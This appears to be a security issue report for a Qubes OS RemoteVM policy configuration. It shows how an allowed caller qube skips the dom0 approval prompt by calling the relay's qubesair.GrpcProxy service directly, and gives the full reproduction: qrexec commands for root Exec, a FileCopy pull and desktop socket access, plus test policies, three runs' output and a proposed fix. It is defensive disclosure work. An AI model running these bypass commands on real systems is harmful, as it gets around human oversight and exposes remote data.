Title: Allowed callers can bypass RemoteVM policy via the relay gRPC service [sec:mid]

A compromised qube allowed to call RemoteVMs can run Exec and FileCopy on a RemoteVM without the dom0 prompt. It can also reach the desktop socket of that RemoteVM without a desktop grant. The qube addresses its call to the relay instead of the RemoteVM and names the RemoteVM and the service in the argument. dom0 allows that call to the gRPC transport service of the relay (`qubesair.GrpcProxy`) without asking, so the rules for calls to a RemoteVM never apply. I reproduced a direct Exec, a FileCopy pull and a connection to the desktop socket on Qubes OS 4.3.2.

The bypass matters once a qube other than the console is an allowed caller. The remote must also have Exec or FileCopy enabled, or run the desktop. The default configuration isn't affected: the console is the only caller, and Exec and FileCopy are off on the agent. The [example in the desktop guide](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/docs/qubesair-desktop.md?plain=1#L30-L39) adds a second caller and grants it the desktop of one RemoteVM. A direct call needs no desktop grant, so that caller can also reach the desktop socket of a RemoteVM it has no grant for. The agent opens the desktop stream for any CA-signed relay certificate, without an entry in its service list. Exec stays limited to the programs on the allow list of the agent, and FileCopy to its allowed directories. The agent keeps UnlockData and RekeyData for the console.

The live run used qubes-core-qrexec 4.3.15 and the `relay-call` and agent of release v0.2.3. dom0 had a hand-written test policy with rules from the gRPC policy in this repository and the SSH policy in qubes-air. The test policy used tags for the caller and the relay. The qube `work` was an allowed caller. `remote-dev1` was a RemoteVM behind the relay qube `relay`. Its test agent ran inside `relay`, with Exec enabled for `/usr/bin/id` and FileCopy for one test directory. A listener stood in for Xpra on the desktop socket. In `work`:

```
printf "[\"/usr/bin/id\"]\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.Exec
```

I expected dom0 to refuse a call that names the relay itself, so that Exec reaches an agent only through the RemoteVM. For a call addressed to a RemoteVM, the policy defaults Exec to `ask` [because it runs a command on the remote](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/grpc-policy.sls#L121-L123). The call printed the following, and the test script added the `EXIT` line:

```
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Exec
relay-call: target=dev1 service="qubesair.Exec" endpoint=127.0.0.1:8443 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
```

Without the direct allow rules in the test policy, the same call printed `Request refused` (exit 126). Ping addressed to `remote-dev1` still reached the agent. With the direct allow rules in place, direct UnlockData and RekeyData calls reached the agent, which refused them.

[Section B of `grpc-policy.sls`](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/grpc-policy.sls#L157-L165) assumes a second policy lookup. Note `[C1]` on line 158 leaves open which source qube dom0 would see. qrexec 4.3 asks the policy once, for the call to the RemoteVM. The qrexec daemon takes the rewritten service name from [the answer](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/qrexec/policy/parser.py#L836-L857) and [runs that service on the relay](https://github.com/QubesOS/qubes-core-qrexec/blob/205db68abd6d89dff1bc03bce8ce0c88749b7248/daemon/qrexec-daemon.c#L1203-L1277). The RemoteVM policy state of this repository [describes the same routing](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/policy.sls#L8-L10): dom0 "routes the call through its relayvm using transport_rpc", and "no relay name appears in these rules". So section B's allow rules on lines 160-162 match only a qube that names the relay itself.

I propose removing the allow rules on lines 160-162 and keeping the deny on line 165. Run offline on the rendered policy, the policy parser of qrexec 4.3.15 allows the direct call. Without those lines the parser refuses the direct call. The decisions for calls addressed to `remote-dev1` stay the same. The existing tests pass with and without those rules, so they don't catch this bypass. Should I open a PR that removes lines 160-162 and adds a regression case to the existing policy tests?

Setup, policies, parser checks and the three runs: https://github.com/faycalbaklouti/qubes-os-security-lab/blob/0140b6104c178a4fbbcd626ae2595104ed77f7f2/proofs/slchris__qubes-air__direct-transport-calls/grpc.md

<details>
<summary>Run 1, test policy with the direct allow rules: Exec, FileCopy and the desktop socket succeed</summary>

The gRPC part of the test, in order. `work$` marks a command in the caller, `dom0$` one in dom0. `remote-dev2` is a second RemoteVM for which the test policy has no rule. In a real deployment every RemoteVM carries the `remote-zone` tag ([lines 118-119](https://github.com/slchris/qubes-salt-config/blob/08470ce01229f97eb4d4c247250c96f5aad9cf15/salt/mgmt/remotevm/grpc-policy.sls#L118-L119)), so that case only shows that a direct call skips the rules for a target.

```text
work$ qrexec-client-vm remote-dev1 qubesair.Ping </dev/null
dom0$ qrexec-policy-exec --assume-yes-for-ask work remote-dev1 qubesair.Exec+
dom0$ qrexec-policy-exec dom0 remote-dev1 qubes.GetAppmenus+
work$ qrexec-client-vm remote-dev1 qubesair.UnlockData </dev/null
work$ qrexec-client-vm remote-dev1 qubesair.StreamDesktop </dev/null
work$ qrexec-client-vm relay qubesair.ConnectDesktop+remote-dev1 </dev/null
work$ qrexec-client-vm remote-dev2 qubesair.Ping </dev/null
work$ printf "[\"/usr/bin/id\"]\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.Exec
work$ printf "pull /tmp/data-dev1/flag.txt\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.FileCopy
work$ printf "[\"/usr/bin/id\"]\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev2+qubesair.Exec
work$ printf "HELLO_XPRA_BYPASS\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.StreamDesktop
work$ printf "dummy-dek\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.UnlockData
work$ printf "dummy-rekey\n" | qrexec-client-vm relay qubesair.GrpcProxy+remote-dev1+qubesair.RekeyData
```

The test policy of runs 1 and 3:

```text
qubesair.Ping           * @tag:remote-work @tag:remote-zone allow
qubesair.Status         * @tag:remote-work @tag:remote-zone allow
qubes.GetAppmenus       * @tag:remote-work @tag:remote-zone allow
qubes.GetAppmenus       * @adminvm                  @tag:remote-zone allow
qubesair.Exec           * @tag:remote-work @tag:remote-zone ask
qubesair.FileCopy       * @tag:remote-work @tag:remote-zone ask
qubes.StartApp          * @tag:remote-work @tag:remote-zone ask
qubesair.Deploy         * @tag:remote-work @tag:remote-zone ask
*                       * @anyvm                    @tag:remote-zone deny
qubesair.ConnectDesktop * work             relay            deny
qubesair.GrpcProxy      * @tag:remote-work @tag:relay       allow
qubesair.GrpcProxy      * @adminvm                  @tag:relay       allow
qubesair.GrpcProxy      * work             @anyvm                    deny
qubesair.SSHProxy       * @tag:remote-work @tag:relay       allow
qubesair.SSHProxy       * work             @anyvm                    deny
```

```text
================ RUN 1: TEST POLICY WITH THE DIRECT ALLOW RULES ================
--- Ping addressed to remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Ping
relay-call: target=dev1 service="qubesair.Ping" endpoint=127.0.0.1:8443 stream=false
pong dev1 1797252662
EXIT=0
--- dom0: policy resolution for Exec addressed to remote-dev1, prompt pre-approved ---
WARNING:root:warning: !compat-4.0 directive in file /etc/qubes/policy.d/35-compat.policy line 16 is transitional and will be deprecated
INFO:policy:qrexec: qubesair.Exec+: work -> remote-dev1: allowed to remote-dev1
user=DEFAULT
result=allow
target=relay
target_uuid=uuid:c33a7417-e037-41a7-b631-89ae38f1793a
autostart=True
requested_target=remote-dev1
service=qubesair.GrpcProxy+remote-dev1+qubesair.Exec+
EXIT=0
--- dom0: policy resolution for its own qubes.GetAppmenus call to remote-dev1 ---
WARNING:root:warning: !compat-4.0 directive in file /etc/qubes/policy.d/35-compat.policy line 16 is transitional and will be deprecated
INFO:policy:qrexec: qubes.GetAppmenus+: dom0 -> remote-dev1: allowed to remote-dev1
user=DEFAULT
result=allow
target=relay
target_uuid=uuid:c33a7417-e037-41a7-b631-89ae38f1793a
autostart=True
requested_target=remote-dev1
service=qubesair.GrpcProxy+remote-dev1+qubes.GetAppmenus+
EXIT=0
--- UnlockData addressed to remote-dev1 ---
Request refused
EXIT=126
--- StreamDesktop addressed to remote-dev1 ---
Request refused
EXIT=126
--- ConnectDesktop for remote-dev1 on the relay, no desktop grant ---
Request refused
EXIT=126
--- Ping addressed to remote-dev2, for which the test policy has no rule ---
Request refused
EXIT=126
--- Direct call: Exec on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Exec
relay-call: target=dev1 service="qubesair.Exec" endpoint=127.0.0.1:8443 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- Direct call: FileCopy pull on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.FileCopy
relay-call: target=dev1 service="qubesair.FileCopy" endpoint=127.0.0.1:8443 stream=false
SECRET_FROM_DEV1_REMOTE_AGENT
EXIT=0
--- Direct call: Exec on remote-dev2 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev2 service=qubesair.Exec
relay-call: target=dev2 service="qubesair.Exec" endpoint=127.0.0.1:8444 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- Direct call: StreamDesktop on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.StreamDesktop
relay-call: target=dev1 service="qubesair.StreamDesktop" endpoint=127.0.0.1:8443 stream=false
XPRA_DESKTOP_SOCKET_REACHED_UID1000
EXIT=0
--- Direct call: UnlockData on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.UnlockData
relay-call: target=dev1 service="qubesair.UnlockData" endpoint=127.0.0.1:8443 stream=false
relay-call: call failed: remote: DENIED: qubesair.UnlockData is restricted to the console-unlock console identity
EXIT=1
--- Direct call: RekeyData on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.RekeyData
relay-call: target=dev1 service="qubesair.RekeyData" endpoint=127.0.0.1:8443 stream=false
relay-call: call failed: remote: DENIED: qubesair.RekeyData is restricted to the console-unlock console identity
EXIT=1
```

</details>

<details>
<summary>Run 2, test policy without the direct allow rules: the direct calls are refused, Ping still works, and the policy decisions for calls addressed to a RemoteVM are unchanged</summary>

The test policy of run 2:

```text
qubesair.Ping           * @tag:remote-work @tag:remote-zone allow
qubesair.Status         * @tag:remote-work @tag:remote-zone allow
qubes.GetAppmenus       * @tag:remote-work @tag:remote-zone allow
qubes.GetAppmenus       * @adminvm                  @tag:remote-zone allow
qubesair.Exec           * @tag:remote-work @tag:remote-zone ask
qubesair.FileCopy       * @tag:remote-work @tag:remote-zone ask
qubes.StartApp          * @tag:remote-work @tag:remote-zone ask
qubesair.Deploy         * @tag:remote-work @tag:remote-zone ask
*                       * @anyvm                    @tag:remote-zone deny
qubesair.ConnectDesktop * work             relay            deny
qubesair.GrpcProxy      * work             @anyvm                    deny
qubesair.GrpcProxy      * @adminvm                  @tag:relay       deny
qubesair.SSHProxy       * work             @anyvm                    deny
```

```text
================ RUN 2: TEST POLICY WITHOUT THE DIRECT ALLOW RULES ================
--- Ping addressed to remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Ping
relay-call: target=dev1 service="qubesair.Ping" endpoint=127.0.0.1:8443 stream=false
pong dev1 1797252667
EXIT=0
--- dom0: policy resolution for Exec addressed to remote-dev1, prompt pre-approved ---
WARNING:root:warning: !compat-4.0 directive in file /etc/qubes/policy.d/35-compat.policy line 16 is transitional and will be deprecated
INFO:policy:qrexec: qubesair.Exec+: work -> remote-dev1: allowed to remote-dev1
user=DEFAULT
result=allow
target=relay
target_uuid=uuid:c33a7417-e037-41a7-b631-89ae38f1793a
autostart=True
requested_target=remote-dev1
service=qubesair.GrpcProxy+remote-dev1+qubesair.Exec+
EXIT=0
--- dom0: policy resolution for its own qubes.GetAppmenus call to remote-dev1 ---
WARNING:root:warning: !compat-4.0 directive in file /etc/qubes/policy.d/35-compat.policy line 16 is transitional and will be deprecated
INFO:policy:qrexec: qubes.GetAppmenus+: dom0 -> remote-dev1: allowed to remote-dev1
user=DEFAULT
result=allow
target=relay
target_uuid=uuid:c33a7417-e037-41a7-b631-89ae38f1793a
autostart=True
requested_target=remote-dev1
service=qubesair.GrpcProxy+remote-dev1+qubes.GetAppmenus+
EXIT=0
--- UnlockData addressed to remote-dev1 ---
Request refused
EXIT=126
--- StreamDesktop addressed to remote-dev1 ---
Request refused
EXIT=126
--- ConnectDesktop for remote-dev1 on the relay, no desktop grant ---
Request refused
EXIT=126
--- Ping addressed to remote-dev2, for which the test policy has no rule ---
Request refused
EXIT=126
--- Direct call: Exec on remote-dev1 ---
Request refused
EXIT=126
--- Direct call: FileCopy pull on remote-dev1 ---
Request refused
EXIT=126
--- Direct call: Exec on remote-dev2 ---
Request refused
EXIT=126
--- Direct call: StreamDesktop on remote-dev1 ---
Request refused
EXIT=126
--- Direct call: UnlockData on remote-dev1 ---
Request refused
EXIT=126
--- Direct call: RekeyData on remote-dev1 ---
Request refused
EXIT=126
```

</details>

<details>
<summary>Run 3, the first test policy again: Exec, FileCopy and the desktop socket succeed again</summary>

```text
================ RUN 3: TEST POLICY WITH THE DIRECT ALLOW RULES AGAIN ================
--- Ping addressed to remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Ping
relay-call: target=dev1 service="qubesair.Ping" endpoint=127.0.0.1:8443 stream=false
pong dev1 1797252670
EXIT=0
--- dom0: policy resolution for Exec addressed to remote-dev1, prompt pre-approved ---
WARNING:root:warning: !compat-4.0 directive in file /etc/qubes/policy.d/35-compat.policy line 16 is transitional and will be deprecated
INFO:policy:qrexec: qubesair.Exec+: work -> remote-dev1: allowed to remote-dev1
user=DEFAULT
result=allow
target=relay
target_uuid=uuid:c33a7417-e037-41a7-b631-89ae38f1793a
autostart=True
requested_target=remote-dev1
service=qubesair.GrpcProxy+remote-dev1+qubesair.Exec+
EXIT=0
--- dom0: policy resolution for its own qubes.GetAppmenus call to remote-dev1 ---
WARNING:root:warning: !compat-4.0 directive in file /etc/qubes/policy.d/35-compat.policy line 16 is transitional and will be deprecated
INFO:policy:qrexec: qubes.GetAppmenus+: dom0 -> remote-dev1: allowed to remote-dev1
user=DEFAULT
result=allow
target=relay
target_uuid=uuid:c33a7417-e037-41a7-b631-89ae38f1793a
autostart=True
requested_target=remote-dev1
service=qubesair.GrpcProxy+remote-dev1+qubes.GetAppmenus+
EXIT=0
--- UnlockData addressed to remote-dev1 ---
Request refused
EXIT=126
--- StreamDesktop addressed to remote-dev1 ---
Request refused
EXIT=126
--- ConnectDesktop for remote-dev1 on the relay, no desktop grant ---
Request refused
EXIT=126
--- Ping addressed to remote-dev2, for which the test policy has no rule ---
Request refused
EXIT=126
--- Direct call: Exec on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.Exec
relay-call: target=dev1 service="qubesair.Exec" endpoint=127.0.0.1:8443 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- Direct call: FileCopy pull on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.FileCopy
relay-call: target=dev1 service="qubesair.FileCopy" endpoint=127.0.0.1:8443 stream=false
SECRET_FROM_DEV1_REMOTE_AGENT
EXIT=0
--- Direct call: Exec on remote-dev2 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev2 service=qubesair.Exec
relay-call: target=dev2 service="qubesair.Exec" endpoint=127.0.0.1:8444 stream=false
uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0
EXIT=0
--- Direct call: StreamDesktop on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.StreamDesktop
relay-call: target=dev1 service="qubesair.StreamDesktop" endpoint=127.0.0.1:8443 stream=false
XPRA_DESKTOP_SOCKET_REACHED_UID1000
EXIT=0
--- Direct call: UnlockData on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.UnlockData
relay-call: target=dev1 service="qubesair.UnlockData" endpoint=127.0.0.1:8443 stream=false
relay-call: call failed: remote: DENIED: qubesair.UnlockData is restricted to the console-unlock console identity
EXIT=1
--- Direct call: RekeyData on remote-dev1 ---
qubesair.GrpcProxy: 转发: source=work target=remote-dev1 service=qubesair.RekeyData
relay-call: target=dev1 service="qubesair.RekeyData" endpoint=127.0.0.1:8443 stream=false
relay-call: call failed: remote: DENIED: qubesair.RekeyData is restricted to the console-unlock console identity
EXIT=1
```

</details>

Models used: finding by Gemini 4 Neon, verification by Gemini 4 Neon and Claude Fable 5.2, review by Claude Opus 5.5, Claude Fable 5.2, Claude Fable 5.1, GPT 6.3 Astra, Gemini 4 Neon and Gemini 4 Carbon, text by Claude Fable 5.2 and Claude Opus 5.5.
Written with AI assistance.
